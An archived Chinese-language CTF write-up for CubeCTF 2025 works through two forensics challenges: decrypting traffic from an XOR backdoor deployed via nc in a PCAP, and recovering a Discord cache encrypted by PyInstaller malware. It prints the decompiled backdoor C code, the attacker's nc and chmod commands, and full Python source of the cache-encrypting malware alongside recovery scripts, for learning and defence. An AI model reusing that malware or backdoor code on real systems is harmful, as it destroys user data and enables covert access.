---
title: CubeCTF 2025
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/CubeCTF2025
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Writeup for CubeCTF 2025 covering forensics (PCAP analysis of XOR-encrypted backdoor, decrypting AES-encrypted Discord
  cache from pyinstaller malware), misc (ge...
license: 版权归原作者所有
content_hash: sha256:8c056c2030693240159fb9021d8b0193c0b5c785250c6b572d623c96757a5113
---

> **原文标题**：CubeCTF 2025
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/CubeCTF2025>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Forensics

## Operator

### Challenge

> I think someone has been hiding secrets on my server. Can you find them?

### Solution

往下翻了下，发现第4条执行了命令`id`，第6条返回了执行结果`uid=0(root) gid=0(root) groups=0(root)`

![CubeCTF2025-1](./images/01.webp)

筛选一下，仅保留[PSH,ACK]的流量

text

```
1tcp.flags == 0x0018
```

![CubeCTF2025-2](./images/02.webp)

发现这几条流量大致情况如下

> 58338->1776：id
> 1776->58338：uid=0(root) gid=0(root) groups=0(root)
> 58338->1776：nc -lvp 2025 > /tmp/xcat
> 47924->2025：【ELF文件的第一部分】
> 47924->2025：【ELF文件的第二部分】
> 47924->2025：【ELF文件的第三部分】
> 58338->1776：chmod +x /tmp/xcat
> 58338->1776：/tmp/xcat -l 2025 > /tmp/supersecret
> 53930->2025：【密文1】
> 53930->2025：【密文2】
> 53930->2025：【密文3】
> 53930->2025：【密文4】
> 53930->2025：【密文5】
> 53930->2025：【密文6】

攻击者在已经获得root权限的服务器上部署了一个加密的通信后门（/tmp/xcat），攻击者使用这个后门从另一台主机向受害服务器秘密地传输一个文件（/tmp/supersecret），因此接下来要做的就是逆向程序并解开密文

提取出ELF文件，反编译得到的伪代码如下：

c

```c
1__int64 __fastcall main(int n3, char **a2, char **a3)
2{
3  char *s1; // rbp
4  int v4; // eax
5  const char *nptr; // rdi
6  unsigned int v7; // eax
7
8  if ( n3 != 3 )
9    return 1LL;
10  s1 = a2[1];
11  v4 = strcmp(s1, "-l");
12  nptr = a2[2];
13  if ( v4 )
14  {
15    strtol(nptr, 0LL, 10);
16    sub_16A0(s1);
17  }
18  else
19  {
20    v7 = strtol(nptr, 0LL, 10);
21    sub_15D0(v7);
22  }
23  return 0LL;
24}
```

main函数接收两个参数，如果第一个参数是-l则调用sub_15D0；如果第一个参数不是-l，则将其视为IP地址，调用sub_16A0。

题目中执行的是/tmp/xcat -l 2025，所以走了sub_15D0的逻辑。

c

```c
1unsigned __int64 __fastcall sub_15D0(__int16 a1)
2{
3  int fd; // eax
4  int fd_1; // ebx
5  int fd_2; // ebp
6  struct sockaddr addr_; // [rsp+0h] [rbp-38h] BYREF
7  unsigned __int64 v6; // [rsp+18h] [rbp-20h]
8
9  v6 = __readfsqword(0x28u);
10  addr_ = 0LL;
11  // ;0x2 -> AF_INET
12  // 0x1 -> SOCK_STREAM
13  fd = socket(2, 1, 0);
14  if ( fd < 0
15    || (fd_1 = fd,
16        addr_.sa_family = 2,
17        *(_WORD *)addr_.sa_data = __ROL2__(a1, 8),
18        *(_DWORD *)&addr_.sa_data[2] = 0,
19        bind(fd, &addr_, 0x10u) < 0)
20    || listen(fd_1, 1) < 0
21    || (fd_2 = accept(fd_1, 0LL, 0LL), fd_2 < 0) )
22  {
23    exit(1);
24  }
25  close(fd_1);
26  sub_1420((unsigned int)fd_2);
27  close(fd_2);
28  return v6 - __readfsqword(0x28u);
29}
```

sub_15D0函数 (监听模式)创建了一个TCP socket，绑定到所有网络接口 (0.0.0.0) 的指定端口（在这里是2025），listen()并accept()一个连接，一旦连接建立它就把这个连接的socket文件描述符交给sub_1420函数处理。

c

```c
1unsigned __int64 __fastcall sub_16A0(char *cp, __int16 a2)
2{
3  int fd_1; // eax
4  unsigned int fd; // ebx
5  struct sockaddr buf; // [rsp+0h] [rbp-38h] BYREF
6  unsigned __int64 v6; // [rsp+18h] [rbp-20h]
7
8  v6 = __readfsqword(0x28u);
9  buf = 0LL;
10  // ;0x2 -> AF_INET
11  // 0x1 -> SOCK_STREAM
12  fd_1 = socket(2, 1, 0);
13  if ( fd_1 < 0
14    || (fd = fd_1, buf.sa_family = 2, *(_WORD *)buf.sa_data = __ROL2__(a2, 8), inet_pton(2, cp, &buf.sa_data[2]) <= 0)
15    || connect(fd, &buf, 0x10u) < 0 )
16  {
17    exit(1);
18  }
19  sub_1420(fd);
20  close(fd);
21  return v6 - __readfsqword(0x28u);
22}
```

sub_1420函数是这个后门的核心。它使用select()同时监视两个地方的数据：

1. **网络socket (fd)**: 从远端（53930）接收数据。
2. **标准输入 (stdin, fd=0)**: 从本地终端读取数据。

当从网络socket收到数据时，recv()接收数据，**buf[j] ^= byte_4010[j & 0xF]**:对收到的每一个字节，都与一个16字节的密钥（byte_4010）进行循环异或（XOR）操作（解密）。write(1, buf, j_1)将解密后的数据写入到标准输出（stdout, fd=1）。

当从标准输入收到数据时，read()读取数据，**buf[i] ^= byte_4010[i & 0xF]**:对读取到的每一个字节，都进行同样的XOR操作（加密）。send():将加密后的数据发送到网络socket。

c

```c
1unsigned __int64 __fastcall sub_1420(int fd)
2{
3  __int64 v1; // rbx
4  __int64 v2; // rax
5  int i_1; // eax
6  size_t i; // rdx
7  int _1; // eax
8  size_t j_1; // rcx
9  __int64 j; // rax
10  fd_set readfds; // [rsp+10h] [rbp-4C8h] BYREF
11  _BYTE buf[1032]; // [rsp+90h] [rbp-448h] BYREF
12  unsigned __int64 v11; // [rsp+498h] [rbp-40h]
13
14  v1 = 1LL << fd;
15  v11 = __readfsqword(0x28u);
16  while ( 1 )
17  {
18    memset(&readfds.fds_bits[2], 0, 112);
19    *(__m128i *)readfds.fds_bits = _mm_load_si128((const __m128i *)&xmmword_2010);
20    v2 = _fdelt_chk(fd);
21    readfds.fds_bits[v2] |= v1;
22    if ( select(fd + 1, &readfds, 0LL, 0LL, 0LL) < 0 )
23      break;
24    if ( (readfds.fds_bits[0] & 1) != 0 )
25    {
26      i_1 = read(0, buf, 0x400uLL);
27      if ( i_1 <= 0 )
28        return v11 - __readfsqword(0x28u);
29      for ( i = 0LL; i != i_1; ++i )
30        buf[i] ^= byte_4010[i & 0xF];
31      if ( send(fd, buf, i, 0) != i )
32        return v11 - __readfsqword(0x28u);
33    }
34    if ( (readfds.fds_bits[_fdelt_chk(fd)] & v1) != 0 )
35    {
36      _1 = recv(fd, buf, 0x400uLL, 0);
37      if ( _1 <= 0 )
38        return v11 - __readfsqword(0x28u);
39      j_1 = _1;
40      for ( j = 0LL; j != j_1; ++j )
41        buf[j] ^= byte_4010[j & 0xF];
42      write(1, buf, j_1);
43    }
44  }
45  perror("select");
46  return v11 - __readfsqword(0x28u);
47}
```

从 byte_4010 中提取出密钥 `040717764269B00BDE1823221EEDF7AE`

text

```
1LOAD:0000000000004010 ; _BYTE byte_4010[16]
2LOAD:0000000000004010 byte_4010       db 4, 7, 17h, 76h, 42h, 69h, 0B0h, 0Bh, 0DEh, 18h, 23h
3LOAD:0000000000004010                                         ; DATA XREF: LOAD:00000000000013FB↑o
4LOAD:0000000000004010                                         ; sub_1420+E↑o
5LOAD:000000000000401B                 db 22h, 1Eh, 0EDh, 0F7h, 0AEh
```

exp如下：

python

```python
1# The 16-byte XOR key
2KEY = bytes.fromhex("040717764269B00BDE1823221EEDF7AE")
3
4# The 6 encrypted chunks received by the malware
5chunks = [
6    "4c6e3b562b1a907fb67150027fcd84cb677265136205d965bb2729",
7    "4d276403300c9063b16846026d82fd",
8    "506f72052749d179bb38504d7388d7d861756e56310cde78b76c4a547bcd99c17062645631069042fe6f424c6acd83c124657256311cc26efe6c4b4767ca85cb24697802620cc87bb16b464614",
9    "45696e0123109c2bb67d5147399ed7c37d2763193249c36ebd6a46563e8499c86b757a173600df65e412",
10    "67727513390a803bb24713522d9fc3da34756429371a8354b36d4f562fb284da30602429325dc967ee2c475141d596cc303e24457a14ba",
11    "4d277f19320c9065b17a4c4667cd91c76a6364563601d17ff0360d28"
12]
13
14total_decrypted_data = bytearray()
15
16print("--- Decrypting Data Chunks ---")
17
18# Process each chunk individually
19for i, hex_chunk in enumerate(chunks):
20    encrypted_bytes = bytes.fromhex(hex_chunk)
21    decrypted_chunk = bytearray()
22
23    # Apply the repeating XOR key, resetting for each chunk
24    for j, byte in enumerate(encrypted_bytes):
25        decrypted_byte = byte ^ KEY[j % len(KEY)]
26        decrypted_chunk.append(decrypted_byte)
27
28    # Add the decrypted chunk to the total
29    total_decrypted_data.extend(decrypted_chunk)
30    print(f"Chunk {i+1} decrypted ({len(encrypted_bytes)} bytes)")
31
32print("\n--- Decryption Complete ---")
33print("Total size:", len(total_decrypted_data), "bytes")
34print("\n--- Restored content of /tmp/supersecret ---")
35
36# Print the final result as a string
37print(total_decrypted_data.decode('utf-8'))
```

运行结果如下：

text

```
1--- Decrypting Data Chunks ---
2Chunk 1 decrypted (27 bytes)
3Chunk 2 decrypted (15 bytes)
4Chunk 3 decrypted (77 bytes)
5Chunk 4 decrypted (42 bytes)
6Chunk 5 decrypted (55 bytes)
7Chunk 6 decrypted (28 bytes)
8
9--- Decryption Complete ---
10Total size: 244 bytes
11
12--- Restored content of /tmp/supersecret ---
13Hi, is this a secure line?
14I sure hope so
15These are some very sensitive notes so I want to be sure they're not exposed
16Anyway, here's my top secret information:
17cube{c00l_0p3r4t0rs_us3_mult1_st4g3_p4yl04ds_8ab49338}
18I hope nobody finds that...
```

flag

```
🚩cube{c00l_0p3r4t0rs_us3_mult1_st4g3_p4yl04ds_8ab49338}
```

## Discord

### Challenge

> I got a really awesome picture from my friend on Discord, but then he deleted it! I asked someone for a program that could get those pictures back, but when I ran it, all it did was close Discord! Send help, I *need* that picture back!
>
> Download the disk image [here: link](https://drive.google.com/file/d/1DLkiKc9725yQTAyz_n7Uls1yGik1PP3A/view?usp=sharing)
>
> **NOTE:** The flag format for this challenge is `uscg{.*}`.

### Solution

攻击者部署了一个名为 encrypt.exe 的恶意程序，其目标是加密用户的 Discord 缓存文件。该程序通过从 Discord 的一个日志文件 (scope_v3.json) 中提取用户的唯一ID，并结合一个硬编码的 salt 和 IV，生成一个 AES-256 加密密钥来执行加密。

encrypt.exe是 pyinstaller 打包的，解包后在[PyLingual](https://pylingual.io/)反编译得到如下代码：

python

```python
1import json
2import os
3from pathlib import Path
4import psutil
5from Cryptodome.Cipher import AES
6from Cryptodome.Protocol.KDF import PBKDF2
7from Cryptodome.Util.Padding import pad
8
9def get_appdata_path() -> Path:
10    if os.getenv('APPDATA') is None:
11        raise RuntimeError('APPDATA environment variable not set??')
12    return Path(str(os.getenv('APPDATA'))).resolve()
13if __name__ == '__main__':
14    for proc in psutil.process_iter():
15        if proc.name() == 'Discord.exe':
16            print(f'Killing Discord (pid {proc.pid})')
17            try:
18                proc.kill()
19            except psutil.NoSuchProcess:
20                print('Process is already dead, ignoring')
21    sentry_path = get_appdata_path() + 'Discord' + 'sentry' + 'scope_v3.json'
22    with open(sentry_path, 'rb') as f:
23        sentry_data = json.load(f)
24    user_id = sentry_data['scope']['user']['id']
25    salt = b'BBBBBBBBBBBBBBBB'
26    key = PBKDF2(str(user_id).encode(), salt, 32, 1000000)
27    iv = b'BBBBBBBBBBBBBBBB'
28    cache_path = get_appdata_path() + 'Discord' + 'Cache' + 'Cache_Data'
29    print(f'Encrypting files in {cache_path}...')
30    for file in cache_path.iterdir():
31        if not file.is_file():
32            continue
33        if file.suffix == '.enc':
34            print(f'Skipping {file} (already encrypted)')
35            continue
36        try:
37            with open(file, 'rb') as fp1:
38                data = fp1.read()
39        except PermissionError:
40                print(f'Skipping {file} (file open)')
41                continue
42            cipher = AES.new(key, AES.MODE_CBC, iv=iv)
43            ciphertext = cipher.encrypt(pad(data, 16))
44            print(f'Encrypting {file}...')
45            with open(file.with_suffix('.enc'), 'wb') as fp2:
46                fp2.write(ciphertext)
47            file.unlink()
```

分析功能：

1. 终止 Discord 进程：
   - 脚本使用 psutil.process_iter() 遍历所有正在运行的进程。
   - 如果找到 Discord.exe，它会打印 “Killing Discord…” 并调用 proc.kill() 将其终止。
   - **目的**：这是为了解除对 Discord 缓存文件的锁定，确保脚本可以读取、加密并删除它们。
2. 提取加密密钥的“密码”：
   - 脚本定位到 %APPDATA%\Discord\sentry\scope_v3.json 文件。
   - 它加载这个 JSON 文件，并从中提取用户的唯一ID：user_id = sentry_data[‘scope’][‘user’][‘id’]。
3. 生成加密密钥 (Key Derivation)：
   - 脚本使用 **PBKDF2** (Password-Based Key Derivation Function 2) 算法从用户ID生成一个32字节（256位）的加密密钥。
   - **密码”(Password)**：就是上一步提取的 Discord 用户ID。
   - **盐 (Salt)**：一个硬编码的值 b’BBBBBBBBBBBBBBBB’。
   - **迭代次数 (Iterations)**：1,000,000 次，这增加了暴力破解的难度。
   - **密钥长度 (dkLen)**：32字节。
4. 文件加密：
   - **目标目录**：%APPDATA%\Discord\Cache\Cache_Data。
   - **加密算法**：**AES-256**，使用 **CBC (Cipher Block Chaining)** 模式。
   - **初始化向量 (IV)**：一个硬编码的值 b’BBBBBBBBBBBBBBBB’ (与 Salt 相同)。
   - **流程**：
     a. 遍历 Cache_Data 目录下的所有文件。
     b. 跳过已经有 .enc 后缀的文件。
     c. 读取原始文件内容。
     d. 使用生成的密钥和IV加密文件内容。
     e. 将加密后的数据写入一个新文件，后缀为 .enc。
     f. 删除 (unlink) 原始文件。

分析 scope_v3.json 文件可以找到 “user”:{“id”:“1334198101459861555”, …}

把 Cache_Data 目录给提取出来，然后遍历里面 `.enc` 文件并解密

下面是解密代码：

python

```python
1import os
2from pathlib import Path
3from Cryptodome.Cipher import AES
4from Cryptodome.Protocol.KDF import PBKDF2
5from Cryptodome.Util.Padding import unpad
6
7# ==============================================================================
8# Step 1: Define all constants and parameters found during reverse engineering
9# ==============================================================================
10
11# The "password" for the key derivation is the user's Discord ID
12USER_ID = "1334198101459861555"
13
14# The hardcoded Salt and IV from the malware
15SALT = b'BBBBBBBBBBBBBBBB'
16IV = b'BBBBBBBBBBBBBBBB'
17
18# PBKDF2 parameters
19ITERATIONS = 1000000
20KEY_LENGTH_BYTES = 32
21
22# Path to the encrypted files
23try:
24    CACHE_PATH = Path("./Cache_Data") # 把 Cache_Data 文件夹提取出来，这里面填 Cache_Data 的路径
25except TypeError:
26    print("[!] ERROR: Could not determine the APPDATA path. Exiting.")
27    exit()
28
29# ==============================================================================
30# Step 2: Re-create the exact same AES key the malware used
31# ==============================================================================
32
33print("[*] Recreating the encryption key using PBKDF2...")
34print(f"    - User ID (Password): {USER_ID}")
35print(f"    - Salt: {SALT.decode()}")
36print(f"    - Iterations: {ITERATIONS}")
37
38# The PBKDF2 function derives the key. All parameters must match exactly.
39# Note: The malware encoded the user ID string to bytes before using it.
40key = PBKDF2(
41    password=USER_ID.encode('utf-8'),
42    salt=SALT,
43    dkLen=KEY_LENGTH_BYTES,
44    count=ITERATIONS
45)
46
47print(f"[+] Key successfully derived: {key.hex()}")
48print("-" * 50)
49
50
51# ==============================================================================
52# Step 3: Find, decrypt, and restore each encrypted file
53# ==============================================================================
54
55if not CACHE_PATH.exists():
56    print(f"[!] Target directory not found: {CACHE_PATH}")
57    print("[!] No files to decrypt. Exiting.")
58    exit()
59
60print(f"[*] Searching for .enc files in: {CACHE_PATH}\n")
61decrypted_count = 0
62failed_count = 0
63
64for file_path in CACHE_PATH.glob('*.enc'):
65    print(f"[*] Found encrypted file: {file_path.name}")
66
67    try:
68        # Read the encrypted content from the .enc file
69        with open(file_path, 'rb') as f_in:
70            ciphertext = f_in.read()
71
72        # Create the AES cipher object with the derived key and hardcoded IV
73        cipher = AES.new(key, AES.MODE_CBC, iv=IV)
74
75        # Decrypt the data and remove the PKCS7 padding
76        padded_plaintext = cipher.decrypt(ciphertext)
77        plaintext = unpad(padded_plaintext, AES.block_size)
78
79        # Create the original filename by removing the '.enc' suffix
80        original_file_path = file_path.with_suffix('')
81
82        # Write the decrypted content to the original file
83        with open(original_file_path, 'wb') as f_out:
84            f_out.write(plaintext)
85
86        print(f"    -> [+] SUCCESS: Decrypted and saved to {original_file_path.name}")
87
88        # Securely remove the encrypted file after successful decryption
89        os.remove(file_path)
90        print(f"    -> [-] Removed {file_path.name}")
91        decrypted_count += 1
92
93    except Exception as e:
94        print(f"    -> [!] ERROR: Failed to decrypt {file_path.name}. Reason: {e}")
95        failed_count += 1
96
97    print() # Add a newline for readability
98
99# ==============================================================================
100# Step 4: Final report
101# ==============================================================================
102print("-" * 50)
103print("Decryption process finished.")
104print(f"Summary: {decrypted_count} files successfully decrypted, {failed_count} files failed.")
```

解密后 Cache_Data 文件夹下的 f_… 和 data_… 文件是 Discord 的缓存文件，整个脚本遍历文件读取它们的文件头，然后给它们的文件名加上对应的后缀

python

```python
1import os
2from pathlib import Path
3
4# ==============================================================================
5# Expanded File Signature Database (Magic Numbers)
6#
7# This dictionary maps a file extension to its signature (in hex bytes).
8# Signatures are ordered from more specific to more general where overlap exists.
9# ==============================================================================
10FILE_SIGNATURES = {
11    # Images
12    '.png': b'\x89\x50\x4E\x47\x0D\x0A\x1A\x0A',
13    '.jpg': b'\xFF\xD8\xFF',
14    '.gif': b'\x47\x49\x46\x38',
15    '.webp': b'\x52\x49\x46\x46', # RIFF format, requires special check
16    '.bmp': b'\x42\x4D',
17    '.ico': b'\x00\x00\x01\x00',
18
19    # Audio
20    '.mp3': b'\x49\x44\x33',      # ID3v2 tag
21    '.flac': b'\x66\x4C\x61\x43',
22    '.wav': b'\x52\x49\x46\x46', # RIFF format, could be WAV or AVI
23    '.ogg': b'\x4F\x67\x67\x53',
24
25    # Video
26    '.mp4': b'\x00\x00\x00\x18\x66\x74\x79\x70', # Common start with 'ftyp'
27    '.mov': b'\x00\x00\x00\x14\x66\x74\x79\x70\x71\x74',
28    '.avi': b'\x52\x49\x46\x46', # RIFF format
29    '.mkv': b'\x1A\x45\xDF\xA3',
30
31    # Archives
32    '.zip': b'\x50\x4B\x03\x04',
33    '.rar': b'\x52\x61\x72\x21\x1A\x07\x00',
34    '.gz': b'\x1F\x8B\x08',
35    '.7z': b'\x37\x7A\xBC\xAF\x27\x1C',
36
37    # Documents
38    '.pdf': b'\x25\x50\x44\x46\x2D',
39
40    # Fonts
41    '.ttf': b'\x00\x01\x00\x00\x00',
42    '.otf': b'\x4F\x54\x54\x4F',
43
44    # Others
45    '.sqlite': b'\x53\x51\x4C\x69\x74\x65\x20\x66\x6f\x72\x6d\x61\x74\x20\x33'
46}
47
48def get_file_type_and_ext(file_path):
49    """
50    Identifies the file type and returns the corresponding extension.
51    """
52    try:
53        with open(file_path, 'rb') as f:
54            file_header = f.read(32)
55            if not file_header:
56                return "Empty File", None
57
58            # Iterate through signatures to find a match
59            for ext, signature in FILE_SIGNATURES.items():
60                if file_header.startswith(signature):
61                    # Special handling for container formats like RIFF (WAV, AVI, WEBP)
62                    if ext in ['.webp', '.wav', '.avi']:
63                        f.seek(8)
64                        fourcc = f.read(4)
65                        if fourcc == b'WEBP':
66                            return "WEBP Image", '.webp'
67                        elif fourcc == b'WAVE':
68                            return "WAV Audio", '.wav'
69                        elif fourcc == b'AVI ':
70                            return "AVI Video", '.avi'
71                        continue # Continue if it's a RIFF but not one we can specify
72
73                    return f"{ext[1:].upper()} File", ext
74
75            return "Unknown Binary", None
76
77    except IOError:
78        return "Read Error", None
79
80
81def main():
82    """
83    Main function to iterate, identify, and rename files in a directory.
84    """
85    target_directory = Path("./Cache_Data") # 这里面填 Cache_Data 的路径
86
87    if not target_directory.is_dir():
88        print(f"[!] Error: Directory not found at '{target_directory}'")
89        return
90
91    print(f"[*] Starting file identification and renaming in: {target_directory}\n")
92
93    summary = {"renamed": 0, "skipped": 0, "unknown": 0, "error": 0}
94    type_counts = {}
95
96    for file_path in sorted(target_directory.iterdir()):
97        if not file_path.is_file():
98            continue
99
100        # Skip files that already have an extension
101        if file_path.suffix:
102            print(f"  - Skipping: {file_path.name:<30} (already has an extension)")
103            summary["skipped"] += 1
104            continue
105
106        file_type, new_ext = get_file_type_and_ext(file_path)
107
108        if new_ext:
109            # Construct the new file path
110            new_file_path = file_path.with_suffix(new_ext)
111
112            # Handle potential file name conflicts
113            counter = 1
114            while new_file_path.exists():
115                new_file_path = file_path.parent / f"{file_path.name}.{counter}{new_ext}"
116                counter += 1
117
118            # Rename the file
119            try:
120                file_path.rename(new_file_path)
121                print(f"  - Renamed:  {file_path.name:<30} -> {new_file_path.name} ({file_type})")
122                summary["renamed"] += 1
123                type_counts[file_type] = type_counts.get(file_type, 0) + 1
124            except OSError as e:
125                print(f"  - Error:    Could not rename {file_path.name}. Reason: {e}")
126                summary["error"] += 1
127        else:
128            print(f"  - Unknown:  {file_path.name:<30} (Type: {file_type})")
129            summary["unknown"] += 1
130
131    # Print a summary report
132    print("\n" + "="*60)
133    print("                      Process Summary")
134    print("="*60)
135    print(f"  - Files Renamed: {summary['renamed']}")
136    print(f"  - Files Skipped (already had extension): {summary['skipped']}")
137    print(f"  - Files with Unknown Type: {summary['unknown']}")
138    print(f"  - Renaming Errors: {summary['error']}")
139    print("\n" + "="*60)
140    print("                 Identified File Type Counts")
141    print("="*60)
142    if not type_counts:
143        print("No new file types were identified and renamed.")
144    else:
145        for f_type, count in sorted(type_counts.items(), key=lambda item: item[1], reverse=True):
146            print(f"  - {f_type:<25}: {count} file(s)")
147    print("="*60)
148
149
150if __name__ == "__main__":
151    main()
```

运行结果如下：

text

```
1[*] Starting file identification and renaming in: Cache_Data
2
3  - Unknown:  data_0                         (Type: Unknown Binary)
4  - Unknown:  data_1                         (Type: Unknown Binary)
5  - Unknown:  data_2                         (Type: Unknown Binary)
6  - Unknown:  data_3                         (Type: Unknown Binary)
7  - Unknown:  f_000001                       (Type: Unknown Binary)
8  - Unknown:  f_000002                       (Type: Unknown Binary)
9  - Unknown:  f_000003                       (Type: Unknown Binary)
10  - Unknown:  f_000004                       (Type: Unknown Binary)
11  - Unknown:  f_000005                       (Type: Unknown Binary)
12  - Unknown:  f_000006                       (Type: Unknown Binary)
13  - Unknown:  f_000007                       (Type: Unknown Binary)
14  - Unknown:  f_000008                       (Type: Unknown Binary)
15  - Unknown:  f_000009                       (Type: Unknown Binary)
16  - Unknown:  f_00000a                       (Type: Unknown Binary)
17  - Unknown:  f_00000b                       (Type: Unknown Binary)
18  - Unknown:  f_00000c                       (Type: Unknown Binary)
19  - Unknown:  f_00000d                       (Type: Unknown Binary)
20  - Unknown:  f_00000e                       (Type: Unknown Binary)
21  - Unknown:  f_00000f                       (Type: Unknown Binary)
22  - Unknown:  f_000010                       (Type: Unknown Binary)
23  - Unknown:  f_000011                       (Type: Unknown Binary)
24  - Unknown:  f_000012                       (Type: Unknown Binary)
25  - Unknown:  f_000013                       (Type: Unknown Binary)
26  - Unknown:  f_000014                       (Type: Unknown Binary)
27  - Unknown:  f_000015                       (Type: Unknown Binary)
28  - Unknown:  f_000016                       (Type: Unknown Binary)
29  - Unknown:  f_000017                       (Type: Unknown Binary)
30  - Unknown:  f_000018                       (Type: Unknown Binary)
31  - Unknown:  f_000019                       (Type: Unknown Binary)
32  - Unknown:  f_00001a                       (Type: Unknown Binary)
33  - Unknown:  f_00001b                       (Type: Unknown Binary)
34  - Unknown:  f_00001c                       (Type: Unknown Binary)
35  - Unknown:  f_00001d                       (Type: Unknown Binary)
36  - Unknown:  f_00001e                       (Type: Unknown Binary)
37  - Unknown:  f_00001f                       (Type: Unknown Binary)
38  - Unknown:  f_000020                       (Type: Unknown Binary)
39  - Unknown:  f_000021                       (Type: Unknown Binary)
40  - Unknown:  f_000022                       (Type: Unknown Binary)
41  - Unknown:  f_000023                       (Type: Unknown Binary)
42  - Unknown:  f_000024                       (Type: Unknown Binary)
43  - Unknown:  f_000025                       (Type: Unknown Binary)
44  - Unknown:  f_000026                       (Type: Unknown Binary)
45  - Unknown:  f_000027                       (Type: Unknown Binary)
46  - Unknown:  f_000028                       (Type: Unknown Binary)
47  - Unknown:  f_000029                       (Type: Unknown Binary)
48  - Unknown:  f_00002a                       (Type: Unknown Binary)
49  - Unknown:  f_00002b                       (Type: Unknown Binary)
50  - Unknown:  f_00002c                       (Type: Unknown Binary)
51  - Unknown:  f_00002d                       (Type: Unknown Binary)
52  - Unknown:  f_00002e                       (Type: Unknown Binary)
53  - Renamed:  f_00002f                       -> f_00002f.gz (GZ File)
54  - Unknown:  f_000030                       (Type: Unknown Binary)
55  - Renamed:  f_000031                       -> f_000031.mp3 (MP3 File)
56  - Renamed:  f_000032                       -> f_000032.mkv (MKV File)
57  - Unknown:  f_000033                       (Type: Unknown Binary)
58  - Unknown:  f_000034                       (Type: Unknown Binary)
59  - Unknown:  f_000035                       (Type: Unknown Binary)
60  - Renamed:  f_000036                       -> f_000036.jpg (JPG File)
61  - Renamed:  f_000037                       -> f_000037.jpg (JPG File)
62  - Renamed:  f_000038                       -> f_000038.mp3 (MP3 File)
63  - Renamed:  f_000039                       -> f_000039.png (PNG File)
64  - Renamed:  f_00003a                       -> f_00003a.png (PNG File)
65  - Unknown:  f_00003b                       (Type: Unknown Binary)
66  - Renamed:  f_00003c                       -> f_00003c.gz (GZ File)
67  - Renamed:  f_00003d                       -> f_00003d.webp (WEBP Image)
68  - Renamed:  f_00003e                       -> f_00003e.webp (WEBP Image)
69  - Renamed:  f_00003f                       -> f_00003f.webp (WEBP Image)
70  - Renamed:  f_000040                       -> f_000040.webp (WEBP Image)
71  - Renamed:  f_000041                       -> f_000041.webp (WEBP Image)
72  - Renamed:  f_000042                       -> f_000042.webp (WEBP Image)
73  - Renamed:  f_000043                       -> f_000043.webp (WEBP Image)
74  - Renamed:  f_000044                       -> f_000044.webp (WEBP Image)
75  - Renamed:  f_000045                       -> f_000045.webp (WEBP Image)
76  - Renamed:  f_000046                       -> f_000046.webp (WEBP Image)
77  - Renamed:  f_000047                       -> f_000047.webp (WEBP Image)
78  - Renamed:  f_000048                       -> f_000048.webp (WEBP Image)
79  - Renamed:  f_000049                       -> f_000049.webp (WEBP Image)
80  - Renamed:  f_00004a                       -> f_00004a.webp (WEBP Image)
81  - Unknown:  f_00004b                       (Type: Unknown Binary)
82  - Renamed:  f_00004c                       -> f_00004c.webp (WEBP Image)
83  - Renamed:  f_00004d                       -> f_00004d.webp (WEBP Image)
84  - Unknown:  f_00004e                       (Type: Unknown Binary)
85  - Renamed:  f_00004f                       -> f_00004f.webp (WEBP Image)
86  - Renamed:  f_000050                       -> f_000050.webp (WEBP Image)
87  - Renamed:  f_000051                       -> f_000051.webp (WEBP Image)
88  - Renamed:  f_000052                       -> f_000052.jpg (JPG File)
89  - Renamed:  f_000053                       -> f_000053.jpg (JPG File)
90  - Renamed:  f_000054                       -> f_000054.jpg (JPG File)
91  - Renamed:  f_000055                       -> f_000055.jpg (JPG File)
92  - Renamed:  f_000056                       -> f_000056.jpg (JPG File)
93  - Renamed:  f_000057                       -> f_000057.jpg (JPG File)
94  - Renamed:  f_000058                       -> f_000058.jpg (JPG File)
95  - Renamed:  f_000059                       -> f_000059.webp (WEBP Image)
96  - Renamed:  f_00005a                       -> f_00005a.webp (WEBP Image)
97  - Renamed:  f_00005b                       -> f_00005b.jpg (JPG File)
98  - Unknown:  f_00005c                       (Type: Unknown Binary)
99  - Unknown:  f_00005d                       (Type: Unknown Binary)
100  - Unknown:  f_00005e                       (Type: Unknown Binary)
101  - Unknown:  f_00005f                       (Type: Unknown Binary)
102  - Unknown:  f_000060                       (Type: Unknown Binary)
103  - Unknown:  f_000061                       (Type: Unknown Binary)
104  - Unknown:  f_000062                       (Type: Unknown Binary)
105  - Unknown:  f_000063                       (Type: Unknown Binary)
106  - Unknown:  f_000064                       (Type: Unknown Binary)
107  - Unknown:  f_000065                       (Type: Unknown Binary)
108  - Unknown:  f_000066                       (Type: Unknown Binary)
109  - Unknown:  f_000067                       (Type: Unknown Binary)
110  - Unknown:  f_000068                       (Type: Unknown Binary)
111  - Unknown:  f_000069                       (Type: Unknown Binary)
112  - Unknown:  f_00006a                       (Type: Unknown Binary)
113  - Unknown:  f_00006b                       (Type: Unknown Binary)
114  - Unknown:  f_00006c                       (Type: Unknown Binary)
115  - Unknown:  f_00006d                       (Type: Unknown Binary)
116  - Unknown:  f_00006e                       (Type: Unknown Binary)
117  - Unknown:  f_00006f                       (Type: Unknown Binary)
118  - Unknown:  f_000070                       (Type: Unknown Binary)
119  - Unknown:  f_000071                       (Type: Unknown Binary)
120  - Unknown:  f_000072                       (Type: Unknown Binary)
121  - Unknown:  f_000073                       (Type: Unknown Binary)
122  - Unknown:  f_000074                       (Type: Unknown Binary)
123  - Unknown:  f_000075                       (Type: Unknown Binary)
124  - Unknown:  f_000076                       (Type: Unknown Binary)
125  - Unknown:  f_000077                       (Type: Unknown Binary)
126  - Unknown:  f_000078                       (Type: Unknown Binary)
127  - Unknown:  f_000079                       (Type: Unknown Binary)
128  - Unknown:  f_00007a                       (Type: Unknown Binary)
129  - Unknown:  f_00007b                       (Type: Unknown Binary)
130  - Unknown:  f_00007c                       (Type: Unknown Binary)
131  - Unknown:  f_00007d                       (Type: Unknown Binary)
132  - Unknown:  f_00007e                       (Type: Unknown Binary)
133  - Unknown:  f_00007f                       (Type: Unknown Binary)
134  - Unknown:  f_000080                       (Type: Unknown Binary)
135  - Unknown:  f_000081                       (Type: Unknown Binary)
136  - Renamed:  f_000082                       -> f_000082.mkv (MKV File)
